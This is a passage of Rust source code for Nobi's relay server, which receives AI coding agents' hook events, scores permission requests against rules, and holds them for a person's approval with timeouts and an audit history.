// The relay server for nobi-hook.
//
// The transport is per OS — a named pipe on Windows (`pipe/named_pipe.rs`), a
// Unix socket on macOS and Linux (`pipe/unix_socket.rs`); everything below it is
// shared. One connection per hook event. Every hook event is forwarded to the
// island as a `hook` event. `PermissionRequest` is the only one
// that keeps its connection open: it goes through the rules (`rules::evaluate`),
// is answered on the spot when a rule, a trusted project or a session grant
// decides, and otherwise waits for a person on the island — and for the relay to
// hang up, which it does when the agent stops waiting (`wait_or_gone`). Every
// outcome lands in the history (`audit`) — including the requests nobody here
// could answer: one too large to read, a question or plan handed straight back,
// one the agent stopped waiting for, and an answer the relay was no longer there
// to receive.
//
// A `PreToolUse` of Claude Code waits as well, for one word: whether the call it
// is about to run is one to ask about (`check`, `brake.rs`). That word is worked
// out here, without a person, and the relay goes on without it soon enough.
//
// A relay that waits for the user's words (`post.rs`) is no hook event: it stays for
// as long as its session does, and gives back the place it came in by.
//
// Claude Code is never blocked by us. Three things guarantee it:
//   * nobi-hook exits cleanly if we are closed, and gives up on connecting
//     within 300 ms when we are there but take nothing: a busy pipe on
//     Windows, a listen queue that stays full on Linux (macOS refuses a full
//     queue at once). An event nobody waits on has 2 s in all;
//   * we only wait for a person once the island has *confirmed* the card is on
//     screen (or queued), so a paused island or a webview that is not listening
//     costs a few hundred milliseconds, not two minutes;
//   * whatever happens we drop the connection after the decision timeout, and
//     the terminal takes over.
// What none of this covers is this process frozen (suspended, stopped in a
// debugger): the kernel still queues the relay's connection and frame, nothing
// here reads them, and a permission request waits the relay's full 113 s.
//
// What we write back is a small JSON line (`{"behavior":"deny","message":…,
// "interrupt":…,"stop":…}`). Turning that into the documented hookSpecificOutput
// is nobi-hook's job, so the wire format Claude Code expects lives in exactly
// one place.

use std::collections::HashMap;
use std::future::Future;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Mutex, PoisonError};
use std::task::Poll;
use std::time::{Duration, Instant};

use serde::Serialize;
use serde_json::{json, Value};
use tauri::{AppHandle, Emitter, Manager};
use tokio::io::{AsyncRead, AsyncReadExt, AsyncWrite, AsyncWriteExt};
use tokio::sync::{mpsc, Semaphore, SemaphorePermit};

use crate::agents::{self, Asks, Tells};
use crate::audit::{self, Entry, Log};
use crate::brake::{self, Stopped};
use crate::far::{self, Guest, Here};
use crate::i18n::{both, fill, pick, say, told, Both};
use crate::inputguard;
use crate::island::WINDOW_LABEL;
use crate::log;
use crate::post::News;
use crate::risk::{Kind, Level};
use crate::rules::{self, Outcome, SessionGrants};
use crate::tell::{self, Word};
use crate::trap::Met;
use crate::{undo, Shared};

/// Slightly under nobi-hook's own 113 s wait, so we always answer first.
pub(crate) const DECISION_TIMEOUT: Duration = Duration::from_secs(108);
/// How long the island gets to say "the card is up" (or "it is queued").
const ACK_TIMEOUT: Duration = Duration::from_millis(800);
/// The same for a call nobody else would ask about: it is made the moment the island is
/// given up on, and a page that has just woken with its computer is only slow.
const ACK_OR_IT_RUNS: Duration = Duration::from_secs(3);
/// And for one that is only practised: no agent stands still for it, and on a slow computer the island that has
/// just been made takes its time.
const ACK_OF_PRACTICE: Duration = Duration::from_secs(20);
const MAX_PAYLOAD: usize = 1 << 20;
const FRAME_TIMEOUT: Duration = Duration::from_secs(2);
/// How long writing an answer may take. The relay is already reading by then;
/// one that is gone fails the write at once.
const WRITE_TIMEOUT: Duration = Duration::from_secs(5);
/// How long a card has to have been in front before it can be approved. The
/// second half of a double click, or the release that ends a hold, otherwise
/// lands on whatever card came up next — unread.
const MIN_VIEW: Duration = Duration::from_millis(350);
/// How long after a card comes up — or its Allow, Send, Approve or batch
/// button moves (`shown`) — the island takes no press (views.ts `ARM_MS`, the
/// same 400 ms: keep them together). A press that began in that time made no
/// click there, so it backs no approval: the second half of a double click
/// must not stand behind a click a program fakes a moment later. Not a
/// millisecond less: a press the island ignored would count here.
pub(crate) const ARMED_AFTER: Duration = Duration::from_millis(400);
/// How soon after a real press of the allow shortcut its approval must arrive.
const HOTKEY_WINDOW: Duration = Duration::from_millis(1500);
/// Connections served at once. A request that waits for its answer holds one all the while.
static CONNECTIONS: Semaphore = Semaphore::const_new(128);
/// How long one more waits for a place: the relay gives up on Nobi a little later.
const PLACE_WAIT: Duration = Duration::from_secs(1);
/// How many wait for one: what floods Nobi doesn't get to hold its files open as well.
static IN_LINE: Semaphore = Semaphore::const_new(256);
/// The event name the health check sends through the real relay.
pub const PING_EVENT: &str = "NobiPing";

/// A decision on its way back to the relay.
pub struct Answer {
    /// The JSON line nobi-hook turns into Claude Code's output.
    pub reply: String,
    /// It ends the agent's turn as well.
    pub stops: bool,
    pub decision: &'static str,
    pub by: &'static str,
    pub message: String,
}

/// What the island can say about a permission request.
pub enum Reply {
    /// The card is on screen or queued, and a person can act on it.
    Ack,
    Decision(Answer),
    /// Nobody will act on it here — the terminal takes it. Carries the reason.
    Decline(&'static str),
}

struct Waiting {
    tx: mpsc::Sender<Reply>,
    level: Level,
    /// The level before any user rule re-scored it (see `rules::Evaluation`).
    engine_level: Level,
    /// The rules would honour a session grant for this request.
    grantable: bool,
    /// What went by before the card could come up (`packages::look`): it comes
    /// off the time a person has.
    spent: Duration,
    queued_at: Instant,
    /// When the island said the card is on screen or queued.
    acked_at: Option<Instant>,
    /// When the card last became the island's front, interactive card.
    shown_at: Option<Instant>,
    session: String,
    tool: String,
    target: String,
    /// Where a session grant for it holds (`rules::Evaluation::grant_place`):
    /// the file a path resolves to, or the folder a command runs in.
    resolved: String,
    /// "permission", or "question" / "plan" for Claude's own interactive tools.
    kind: &'static str,
    /// A file write or edit. Its target is only the path: what goes into the
    /// file is on its own card, never in the batch row, so no batch allows it.
    writes: bool,
    /// What the island was sent, for an island that reloads while it waits. Its
    /// `tool_input` is echoed back with the answer to a question or a plan.
    payload: Value,
    /// What the history says of it, should Nobi end while it waits.
    entry: Entry,
}

impl Waiting {
    /// Since when a person can have been looking at this card.
    fn on_screen_since(&self) -> Instant {
        self.shown_at.or(self.acked_at).unwrap_or(self.queued_at)
    }

    /// Batch approval material: a permission request that is low as scored now
    /// and was low before any rule calmed it down, and that the batch row shows
    /// whole — not a file write, whose content only its own card shows, nor one of
    /// another machine, whose name does.
    fn batchable(&self) -> bool {
        let low = self.level == Level::Low && self.engine_level == Level::Low;
        self.kind == "permission" && !self.writes && low && !far::is_far(&self.session)
    }
}

/// Claude's tools that wait for the user rather than for permission. They are
/// answered with the input sent back (plus the answers), never by a rule.
/// A question or a plan: nothing to score and nothing a rule, a trusted
/// project or a grant may answer — only the user can (CLAUDE.md). A rule whose
/// pattern happens to match the question's or the plan's text decided nothing,
/// so the history doesn't name it either.
fn user_only(eval: &mut rules::Evaluation) {
    eval.outcome = Outcome::Ask;
    eval.assessment.level = Level::Low;
    eval.engine_level = Level::Low;
    eval.assessment.findings.clear();
    eval.grantable = false;
    eval.note = None;
    eval.rule = None;
    eval.by = None;
    eval.message = None;
}

fn interactive_kind(tool: &str) -> Option<&'static str> {
    match tool {
        "AskUserQuestion" => Some("question"),
        "ExitPlanMode" => Some("plan"),
        _ => None,
    }
}

/// Permission requests the island has been told about.
#[derive(Default)]
pub struct Pending(Mutex<HashMap<String, Waiting>>);

impl Pending {
    /// Notes the island's acknowledgement of a card (the first one counts) and
    /// hands back the request's channel — None when nothing waits for it any
    /// more.
    fn ack(&self, request_id: &str, now: Instant) -> Option<mpsc::Sender<Reply>> {
        let mut map = self.0.lock().unwrap();
        let waiting = map.get_mut(request_id)?;
        waiting.acked_at.get_or_insert(now);
        Some(waiting.tx.clone())
    }

    /// Whether a request is waiting for its answer right now. An update waits for it.
    pub fn is_waiting(&self) -> bool {
        !self.0.lock().unwrap().is_empty()
    }
}

/// The pings that came in last. The setup tries every agent it connects, several at a time: with a place for one only,
/// each wiped out the one before, and a way that works was called broken.
#[derive(Default)]
pub struct Pings(Mutex<std::collections::VecDeque<String>>);

impl Pings {
    const MOST: usize = 32;

    fn came(&self, nonce: String) {
        let mut all = self.0.lock().unwrap();
        all.truncate(Self::MOST - 1);
        all.push_front(nonce);
    }

    pub fn has(&self, nonce: &str) -> bool {
        self.0.lock().unwrap().iter().any(|one| one == nonce)
    }
}

#[derive(Default)]
pub struct Health {
    pub pings: Pings,
    /// The last event of every agent, by the first word of its name.
    pub heard: Mutex<HashMap<String, AgentActivity>>,
    /// Why nothing can come in, once that is more than a moment's trouble.
    shut: Mutex<Option<Shut>>,
}

/// So many tries to open the way in fail before anybody is told: a Nobi that is just ending, or has just been
/// updated, lets go of its place within the three seconds they take.
const TOLD_FROM: u32 = 4;

impl Health {
    /// The way in couldn't be opened, and `tries` failed before. Whether that is news to the windows.
    fn shuts(&self, tries: u32, why: Shut) -> bool {
        let mut shut = self.shut.lock().unwrap_or_else(PoisonError::into_inner);
        let is_news = tries >= TOLD_FROM && shut.as_ref() != Some(&why);
        if is_news {
            *shut = Some(why);
        }
        is_news
    }

    /// It is open. Whether that is news to the windows.
    fn opens(&self) -> bool {
        self.shut.lock().unwrap_or_else(PoisonError::into_inner).take().is_some()
    }
}

/// Why the relay finds no way in.
#[derive(Clone, Debug, PartialEq)]
enum Shut {
    /// Another Nobi, or another program, answers in its place.
    Held,
    /// The folder of the socket is a link, or somebody else's.
    #[cfg_attr(windows, allow(dead_code))]
    NotOurs(String),
    /// What the system says to opening it.
    Refused(String, String),
}

impl Shut {
    fn why(&self) -> String {
        match self {
            Shut::Held => pick(
                "Another Nobi, or another program, is in its place.",
                "Yerinde başka bir Nobi ya da başka bir program var.",
            )
            .into(),
            Shut::NotOurs(folder) => say!(
                "{folder} isn't a folder of your own: it is a link, or belongs to somebody else.",
                "{folder} sana ait bir klasör değil: ya sembolik bir bağlantı ya da başkasının.",
                folder = folder
            ),
            Shut::Refused(path, err) => {
                say!("Can't open {path}: {err}", "{path} açılamıyor: {err}", path = path, err = err)
            }
        }
    }
}

/// That no agent can reach Nobi, and why: two sentences, as the windows show them.
#[derive(Clone, Serialize)]
pub struct OutOfReach {
    says: String,
    why: String,
}

impl std::fmt::Display for OutOfReach {
    fn fmt(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
        write!(f, "{} {}", self.says, self.why)
    }
}

/// Nothing as long as the agents reach Nobi.
#[tauri::command(async)]
pub fn out_of_reach(app: AppHandle) -> Option<OutOfReach> {
    let shut = app.state::<Health>().shut.lock().unwrap_or_else(PoisonError::into_inner).clone();
    let says = pick("No agent can reach Nobi.", "Hiçbir ajan Nobi'ye ulaşamıyor.").into();
    shut.map(|shut| OutOfReach { says, why: shut.why() })
}

/// Tells every window whether the agents reach Nobi, in the user's language.
pub fn tell_reach(app: &AppHandle) {
    let _ = app.emit("out-of-reach", out_of_reach(app.clone()));
}

/// For the ways in: it couldn't be opened, and `tries` failed before.
fn shut(app: &AppHandle, tries: u32, why: Shut) {
    if app.state::<Health>().shuts(tries, why) {
        tell_reach(app);
    }
}

/// For the ways in: it is open.
fn opened(app: &AppHandle) {
    if app.state::<Health>().opens() {
        tell_reach(app);
    }
}

#[derive(Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct AgentActivity {
    pub event: String,
    pub at: u64,
}

static COUNTER: AtomicU64 = AtomicU64::new(1);

pub(crate) fn next_id() -> String {
    format!("{}-{}", std::process::id(), COUNTER.fetch_add(1, Ordering::Relaxed))
}

#[cfg(windows)]
mod named_pipe;
#[cfg(unix)]
mod unix_socket;

#[cfg(windows)]
use named_pipe as transport;
#[cfg(unix)]
use unix_socket as transport;

/// One connection from nobi-hook, whatever carries it.
pub(crate) trait Conn: AsyncRead + AsyncWrite + Unpin + Send + 'static {
    /// Takes a line for whoever is at the other end. False when it never got there.
    fn takes(&mut self, line: &str) -> impl Future<Output = bool> + Send {
        async move {
            let write = async { self.write_all(line.as_bytes()).await.is_ok() && self.flush().await.is_ok() };
            tokio::time::timeout(WRITE_TIMEOUT, write).await.unwrap_or(false)
        }
    }

    /// Ends the conversation once the relay has had whatever we wrote; it then
    /// sees end-of-file.
    fn close(&mut self) -> impl Future<Output = ()> + Send;
}

/// Starts listening for nobi-hook.
pub fn start(app: AppHandle) {
    transport::start(app);
}

fn str_of<'a>(v: &'a Value, key: &str) -> &'a str {
    v.get(key).and_then(Value::as_str).unwrap_or("")
}

/// The project's name: its folder's, also for a session in a work tree of its own.
pub(crate) fn folder_name(cwd: &str) -> String {
    if far::is_far(cwd) {
        // Of one on another machine, all of its address: a folder here may have the same name.
        return cwd.trim_end_matches('/').to_string();
    }
    let cwd = crate::worktrees::at_home(cwd);
    cwd.trim_end_matches(['\\', '/']).rsplit(['\\', '/']).next().unwrap_or("").to_string()
}

/// What the island is told when a rule decided without it.
#[derive(Serialize, Clone)]
#[serde(rename_all = "camelCase")]
struct AutoDecision<'a> {
    session_id: &'a str,
    cwd: &'a str,
    tool: &'a str,
    target: &'a str,
    level: Level,
    outcome: Outcome,
    by: Option<&'static str>,
    rule: Option<&'a str>,
    note: Option<&'a str>,
}

/// One line from the relay.
#[derive(Debug, PartialEq)]
enum Frame {
    Line(Vec<u8>),
    /// Longer than MAX_PAYLOAD: refused, with as much of it as had arrived.
    TooLong(Vec<u8>),
}

/// The next line, or None when the relay hung up (or failed) before ending one.
async fn read_frame(pipe: &mut (impl AsyncRead + Unpin)) -> Option<Frame> {
    let mut frame = Vec::new();
    let mut chunk = [0u8; 4096];
    loop {
        let n = pipe.read(&mut chunk).await.ok()?;
        if n == 0 {
            return None;
        }
        let newline = chunk[..n].iter().position(|&b| b == b'\n');
        let end = newline.unwrap_or(n);
        if frame.len() + end > MAX_PAYLOAD {
            return Some(Frame::TooLong(frame));
        }
        frame.extend_from_slice(&chunk[..end]);
        if newline.is_some() {
            return Some(Frame::Line(frame));
        }
    }
}

/// How long to wait before the relay's way in is opened again, after `tries` that failed.
fn pause(tries: u32) -> Duration {
    Duration::from_millis(200u64 << tries.min(5)).min(Duration::from_secs(5))
}

/// The top-level string fields of a JSON object that may be cut off anywhere:
/// enough to say what an oversized request was. Nested objects and arrays are
/// skipped, so a `tool_name` inside the tool's own input cannot pose as the
/// request's.
fn top_level_strings(data: &[u8], wanted: &[&str]) -> HashMap<String, String> {
    let mut found = HashMap::new();
    let (mut depth, mut i) = (0usize, 0usize);
    let mut key: Option<String> = None;
    let mut value_next = false;
    while i < data.len() {
        match data[i] {
            b'"' => {
                let start = i;
                i += 1;
                while i < data.len() && data[i] != b'"' {
                    i += if data[i] == b'\\' { 2 } else { 1 };
                }
                // Cut inside a string: nothing more to read.
                let Some(token) = data.get(start..=i) else { break };
                if depth == 1 {
                    let text = serde_json::from_slice::<String>(token).ok();
                    if value_next {
                        if let (Some(k), Some(v)) = (key.take(), text) {
                            if wanted.contains(&k.as_str()) {
                                found.insert(k, v);
                            }
                        }
                        value_next = false;
                    } else {
                        key = text;
                    }
                }
            }
            b':' if depth == 1 => value_next = true,
            b',' if depth == 1 => {
                key = None;
                value_next = false;
            }
            b'{' | b'[' => {
                depth += 1;
                if depth > 1 {
                    value_next = false;
                }
            }
            b'}' | b']' => depth = depth.saturating_sub(1),
            _ => {}
        }
        i += 1;
    }
    found
}

/// The agent's plugin can have it ask the user about the call this is about (OpenCode 2, Hermes).
fn can_ask(payload: &Value) -> bool {
    payload.get("nobi_can_ask").and_then(Value::as_bool) == Some(true)
}

/// The processes above the session, nearest first, as the relay found them.
pub(crate) fn parents_of(payload: &Value) -> Vec<(u32, String)> {
    let above = payload.get("nobi_parents").and_then(Value::as_array).into_iter().flatten();
    above.filter_map(|p| Some((u32::try_from(p["pid"].as_u64()?).ok()?, str_of(p, "name").to_string()))).collect()
}

/// The agent itself among the processes above its relay: the first that is no shell (SHELLS in src/island/hooks.ts).
fn agent_of(parents: &[(u32, String)]) -> Option<u32> {
    const SHELLS: [&str; 12] =
        ["sh", "bash", "zsh", "dash", "fish", "cmd", "powershell", "pwsh", "env", "nice", "sudo", "conhost"];
    let is_shell = |name: &str| SHELLS.contains(&name.to_ascii_lowercase().trim_end_matches(".exe"));
    parents.iter().find(|(_, name)| !is_shell(name)).map(|(pid, _)| *pid)
}

fn accept<C: Conn>(app: AppHandle, pipe: C) {
    let Ok(line) = IN_LINE.try_acquire() else { return turned_away() };
    tauri::async_runtime::spawn(async move {
        let place = tokio::time::timeout(PLACE_WAIT, CONNECTIONS.acquire()).await;
        drop(line);
        let Ok(Ok(permit)) = place else { return turned_away() };
        handle(app, pipe, permit).await;
    });
}

/// An event nobody had room for: the relay sees the connection close, and its agent goes on
/// as it would without Nobi. That is worth a line, once a minute.
fn turned_away() {
    static SAID: Mutex<Option<Instant>> = Mutex::new(None);
    let mut said = SAID.lock().unwrap_or_else(PoisonError::into_inner);
    if said.is_none_or(|at| at.elapsed() >= Duration::from_secs(60)) {
        *said = Some(Instant::now());
        log::line("too many events at once: some went by unheard");
    }
}

/// `permit`: its place among `CONNECTIONS`, held for as long as it is served.
async fn handle<C: Conn>(app: AppHandle, mut pipe: C, permit: SemaphorePermit<'static>) {
    let arrived = Instant::now();
    let line = match tokio::time::timeout(FRAME_TIMEOUT, read_frame(&mut pipe)).await {
        Ok(Some(Frame::Line(line))) => line,
        Ok(Some(Frame::TooLong(start))) => {
            if let Some(reply) = too_long(&app, &start) {
                deliver(&mut pipe, &reply).await;
            }
            pipe.close().await;
            return;
        }
        _ => return,
    };
    let Ok(mut payload) = serde_json::from_slice::<Value>(&line) else { return };
    if !payload.is_object() {
        return;
    }
    if speaks_for_another(&payload) {
        pipe.close().await;
        log::line("something here spoke for another machine: it wasn't heard");
        return;
    }
    let practised = crate::practice::mark(&mut payload);
    // A request the relay could not read: history only — before any card,
    // rule or grant could see it. Nothing waits for an answer.
    if payload.get(UNREADABLE).and_then(Value::as_bool) == Some(true) {
        pipe.close().await;
        unreadable(&app, &payload);
        return;
    }

    let event = str_of(&payload, "hook_event_name").to_string();
    if event == PING_EVENT {
        let nonce = str_of(&payload, "nonce").to_string();
        app.state::<Health>().pings.came(nonce);
        pipe.close().await;
        return;
    }
    if event == crate::said::EVENT {
        crate::said::serve(&app, &mut pipe, &payload, permit).await;
        pipe.close().await;
        return;
    }
    if event == crate::post::EVENT {
        // It stays for as long as its session does, and no request is to miss its place for that.
        drop(permit);
        let tell = |news: News| {
            let _ = match news {
                News::Listens(session) => app.emit_to(WINDOW_LABEL, "session-listens", session),
                News::Lost(session, text) => {
                    let text = crate::enclosed::lost(&app, session, text);
                    app.emit_to(WINDOW_LABEL, "session-lost", json!({ "session": session, "text": text }))
                }
            };
        };
        crate::post::serve(&mut pipe, &payload, parents_of(&payload), tell).await;
        pipe.close().await;
        return;
    }
    if crate::post::is_errand(&payload) {
        pipe.close().await;
        return;
    }
    // No agent said this one: Settings would call Claude Code heard from.
    if !event.is_empty() && !practised {
        let agent = agents::connection_of(str_of(&payload, "agent_name"));
        let health = app.state::<Health>();
        let mut heard = health.heard.lock().unwrap();
        // Tools of any name may speak to Nobi: only so many are kept.
        if heard.len() < 64 || heard.contains_key(&agent) {
            heard.insert(agent, AgentActivity { event, at: audit::now_ms() });
        }
    }
    serve(app, pipe, payload, Came { arrived, practised, guest: None }).await;
}

/// Whether this says it is another machine's: it goes by a name that only Nobi gives (`far`). Nobody who comes through
/// this door is on one.
fn speaks_for_another(payload: &Value) -> bool {
    ["session_id", "cwd", "nobi_root"].iter().any(|key| far::is_far(str_of(payload, key)))
}

/// An event of an agent on another machine, and whoever waits there for the word on it.
pub(crate) async fn from_afar<C: Conn>(app: AppHandle, pipe: C, payload: Value, guest: Guest) {
    serve(app, pipe, payload, Came { arrived: Instant::now(), practised: false, guest: Some(guest) }).await;
}

/// How an event came in.
struct Came {
    arrived: Instant,
    practised: bool,
    /// Whose it is, if it came from another machine.
    guest: Option<Guest>,
}

/// Has the engine and the rules look at a request, by the places of the machine it is about.
fn judged(
    guest: Option<&Guest>,
    req: &rules::Request,
    learned: &[crate::risk::Finding],
    settings: &crate::settings::Settings,
    grants: &SessionGrants,
) -> rules::Evaluation {
    let judge = |req: &rules::Request| rules::evaluate_with(req, learned, settings, grants);
    match guest {
        Some(guest) => guest.judges(|| judge(&rules::Request { cwd: &guest.folder, ..*req })),
        None => judge(req),
    }
}

/// Hears an event out and answers it. Nearly all of it is the same wherever the agent runs; what touches this computer
/// for the session is only done `here`, and asks for that.
async fn serve<C: Conn>(app: AppHandle, mut pipe: C, mut payload: Value, came: Came) {
    let Came { arrived, practised, guest } = came;
    let guest = guest.as_ref();
    let mut event = str_of(&payload, "hook_event_name").to_string();
    let named = |key: &str| Here::named(str_of(&payload, key));
    let here = named("session_id").zip(named("cwd")).filter(|_| guest.is_none());

    if here.is_some() && payload.get("nobi_parents").is_some() && str_of(&payload, "agent_name") == "Codex" {
        let above = parents_of(&payload);
        let (session, cwd) = (str_of(&payload, "session_id").to_string(), str_of(&payload, "cwd").to_string());
        let says =
            tauri::async_runtime::spawn_blocking(move || crate::codex::whereabouts(&above, &session, &cwd)).await;
        if let Ok(Some(says)) = says {
            crate::codex::correct(&mut payload, says);
        }
    }
    // The page has no use for where in its terminal a session runs.
    let place = payload.as_object_mut().and_then(|fields| fields.remove("nobi_place"));
    // Nor for where a picture lies that a call has written: it gets a number for it.
    let pictures = payload.as_object_mut().and_then(|fields| fields.remove("nobi_pictures"));
    if let Some((session, _)) = &here {
        crate::jump::note(session, place.as_ref());
        crate::pulse::note(&app, &mut payload);
    }

    let settings = app.state::<Shared>().settings.lock().unwrap().clone();
    if !off(&settings, crate::trap::TRAP) {
        let first = payload.as_object_mut().and_then(|fields| fields.remove("nobi_first"));
        if let Some(first) = first.as_ref().and_then(Value::as_str) {
            crate::trap::begins_with(str_of(&payload, "session_id"), first);
        }
        // The island makes nothing of a session out of a status line, nor of anything while it is paused.
        if event != "StatusLine" && !brake::paused() {
            crate::trap::remind(&mut payload);
        }
    }
    if here.is_some() {
        let above: Vec<u32> = parents_of(&payload).into_iter().map(|(pid, _)| pid).collect();
        crate::its_window::heard(&event, &payload, above.clone());
        crate::quiet::works_in(above);
    }
    // Who listens to the microphone the system may take a moment to say: not on this thread.
    let quiet = settings.clone();
    let quiet = tauri::async_runtime::spawn_blocking(move || crate::quiet::reason(&quiet)).await;
    payload["nobi_quiet"] = json!(quiet.ok().flatten());

    // Whose screen the call works, for the island to say (src/core/hands.ts). The one of another machine nobody sees.
    let works = |tool: &str, input: &Value| here.as_ref().and_then(|_| crate::risk::hands_on(tool, input));
    if let Some(on) = works(str_of(&payload, "tool_name"), &payload["tool_input"]) {
        payload["nobi_screen"] = json!(on);
    }

    // The relay waits for a word on this one (`words.rs` there).
    let hears = payload.get(CHECK).and_then(Value::as_bool) == Some(true);
    let unread = tell::heard(str_of(&payload, "session_id"), str_of(&payload, "agent_name"), &event, hears);
    if let Some((session, cwd)) = &here {
        crate::bounds::heard(&crate::bounds::Heard {
            session,
            cwd,
            starts: event == "SessionStart",
            agent: agent_of(&parents_of(&payload)),
        });
        if str_of(&payload, "agent_id").is_empty() {
            tell::works_in(session, cwd);
        }
        if event == "UserPromptSubmit" {
            crate::post::asked(session, str_of(&payload, "prompt"));
            crate::enclosed::unnamed(&mut payload);
            if str_of(&payload, "agent_id").is_empty() {
                crate::made::asked(session);
            }
        }
        if let Some(pictures) = pictures {
            crate::made::heard(&app, session, cwd, &pictures);
        }
        crate::awake::heard(&event, &payload, &parents_of(&payload));
        crate::programs::works_for(session, &parents_of(&payload));
    }
    if !unread.is_empty() {
        payload["nobi_unread"] = json!(unread);
    }
    if !hears
        && here.is_some()
        && matches!(event.as_str(), "PreToolUse" | "PostToolUse")
        && agents::is_told_afterwards(str_of(&payload, "agent_name"), str_of(&payload, "tool_name"))
    {
        // Nobody can ask before it: what crosses a bound of its task is at least said.
        if let Some(why) = crossed(&settings, &payload, &app.state::<SessionGrants>()) {
            payload["nobi_crossed"] = json!(why);
        }
    }
    if here.is_some()
        && settings.quiet_when_seen
        && matches!(event.as_str(), "Stop" | "StopFailure" | "PostModelRequest")
    {
        let pids: Vec<u32> = parents_of(&payload).into_iter().map(|(pid, _)| pid).collect();
        // A window list to go through: not on this thread, which others' events wait for.
        let seen = tauri::async_runtime::spawn_blocking(move || crate::focus::in_front(&pids)).await;
        if seen.unwrap_or(false) {
            payload["nobi_seen"] = json!(true);
        }
    }
    if matches!(event.as_str(), "Stop" | "StopFailure" | "SessionEnd") {
        turn_over(&app, &settings, &payload);
        if event != "SessionEnd" && here.is_some() {
            crate::plans::turn_over(&app, &settings, str_of(&payload, "agent_name"));
        }
        if tell::gave_in(str_of(&payload, "session_id")) {
            payload["nobi_stopped"] = json!(true);
        }
    }
    // What the turn left open of its deletes is settled with it.
    if matches!(event.as_str(), "Stop" | "StopFailure" | "SessionEnd" | "UserPromptSubmit") {
        brake::forget_answers(str_of(&payload, "session_id"));
        settle_deletes(&app, &mut payload, true).await;
    }
    if event == "SessionEnd" {
        if app.state::<SessionGrants>().forget_session(str_of(&payload, "session_id")) {
            crate::grants_changed(&app);
        }
        brake::forget_session(str_of(&payload, "session_id"));
        crate::trap::closed(str_of(&payload, "session_id"));
        if let Some((session, cwd)) = &here {
            crate::jump::forget(session);
            crate::its_window::forget(session);
            crate::codex::forget(session);
            crate::pulse::forget(session);
            crate::programs::left(session);
            crate::enclosed::over(session);
            crate::made::over(session);
            crate::worktrees::over(cwd);
        }
    }
    // The island asks on this connection, for so long, about a call that is about
    // to run: the agent has no request of its own for it.
    let mut held = None;
    if event == "PreToolUse" && hears {
        held = check(&app, &settings, &mut pipe, &mut payload, guest).await;
        if held.is_none() {
            pipe.close().await;
            return;
        }
        event = str_of(&payload, "hook_event_name").to_string();
    }
    if event != "PermissionRequest" {
        if matches!(event.as_str(), "PostToolUse" | "PostToolUseFailure") {
            if let Some((session, _)) = &here {
                crate::mcp::ran(session, str_of(&payload, "tool_name"));
            }
            ran_unasked(&app, &settings, &mut payload);
            settle_deletes(&app, &mut payload, false).await;
        }
        if event == "Notification" && str_of(&payload, "notification_type") == "permission_prompt" {
            asks_in_its_window(&mut payload);
        }
        let warning = trapped(&settings, &mut payload);
        let ended = hears && pass_on(&mut pipe, &mut payload, &event, warning).await;
        let starts = here.clone().filter(|_| event == "SessionStart" && !off(&settings, crate::mcp::CHANGED));
        let agent = str_of(&payload, "agent_name").to_string();
        let brought = match event.as_str() {
            "SessionStart" | "UserPromptSubmit" => true,
            "PostToolUse" => crate::selfstart::brings_commits(str_of(&payload["tool_input"], "command")),
            _ => false,
        };
        let seen = here.clone().filter(|_| brought && !off(&settings, crate::selfstart::STARTS));
        let _ = app.emit_to(WINDOW_LABEL, "hook", payload.clone());
        pipe.close().await;
        if ended {
            ended_by_us(&app, &settings, payload).await;
        }
        if let Some((session, cwd)) = starts {
            tell_mcp_changes(&app, session, cwd, agent).await;
        }
        if let Some((session, cwd)) = seen {
            tell_self_starts(&app, session, cwd).await;
        }
        return;
    }

    let tool = str_of(&payload, "tool_name").to_string();
    let cwd = str_of(&payload, "cwd").to_string();
    let session = str_of(&payload, "session_id").to_string();
    let settings = if practised { crate::practice::harmless(settings) } else { settings };
    let call = str_of(&payload, "tool_use_id").to_string();
    let input = payload.get("tool_input").cloned().unwrap_or(Value::Null);
    let truncated = payload.get("nobi_truncated").and_then(Value::as_bool).unwrap_or(false);
    let (agent, entrypoint) = (str_of(&payload, "agent_name").to_string(), str_of(&payload, "entrypoint").to_string());
    let about = brake::About { session: &session, id: &call, tool: &tool, input: &input };

    // Nothing is decided here that nobody could look up: whoever has had its share of the history isn't heard.
    if guest.is_some_and(|guest| !guest.may_be_kept()) {
        if let (Some(_), Unanswered::Refused(message)) = (held, unanswered("busy", &agent, &session, false, false)) {
            deliver(&mut pipe, &deny_reply(&message, false)).await;
        }
        pipe.close().await;
        return;
    }

    // An agent no hook can answer (`nobi-hook --agent <name>`): no card, no answer.
    let shown_only = str_of(&payload, "nobi_agent").to_string();
    if !shown_only.is_empty() {
        pipe.close().await;
        let _ = brake::asks_in_its_window(&session);
        // It has a question of its own, then, for what the island holds and nobody answers.
        if shown_only == "Crush" {
            brake::asks_itself(&session, true);
        }
        left_to_agent(&app, &settings, payload, &shown_only, guest);
        return;
    }
    // In the Claude app a call comes as a request, and only this can still stop it.
    let gated = held.is_none() && str_of(&payload, "nobi_via") == "PreToolUse";
    if gated && tell::word(&session, "PreToolUse", !str_of(&payload, "agent_id").is_empty()) == Word::Stop {
        stop_before(&app, &settings, &mut pipe, &mut payload, guest).await;
        pipe.close().await;
        return;
    }
    // The user has just allowed this very call, while it was held: this is the
    // agent's own question about it.
    if held.is_none() && brake::already_allowed(&about) {
        log::line(format!("PermissionRequest tool={tool}: allowed on the island a moment ago"));
        deliver(&mut pipe, &json!({ "behavior": "allow" })).await;
        pipe.close().await;
        return;
    }

    if held.is_none() && agents::is_no_question(&agent, brake::Mode::of(str_of(&payload, "permission_mode"))) {
        pipe.close().await;
        return;
    }

    let interactive = interactive_kind(&tool);
    // Whether it is asked at all because of the brake.
    let stopped = brake::asked(&about);
    let patience = held.map(|hold| hold.within).or_else(|| agents::patience(&agent));
    let (Some(patience), false) = (patience, matches!(stopped, Some((_, Stopped::InItsWindow)))) else {
        // It asks in its own window, where only the user can answer, or it won't
        // wait for one here.
        pipe.close().await;
        left_to_agent(&app, &settings, payload, &agent, guest);
        return;
    };
    let stopped = stopped.map(|(mode, _)| mode);
    // What the registries say about the packages it installs, before anything
    // could let it through: a cut command may hide one, so it goes unasked.
    let mut learned = match &here {
        Some((_, cwd)) if settings.package_check && interactive.is_none() && !truncated => {
            crate::packages::look(&tool, &input, cwd).await
        }
        _ => Vec::new(),
    };
    let deletes = here
        .as_ref()
        .filter(|_| settings.undo_days > 0 && interactive.is_none() && crate::risk::may_delete(&tool, &input));
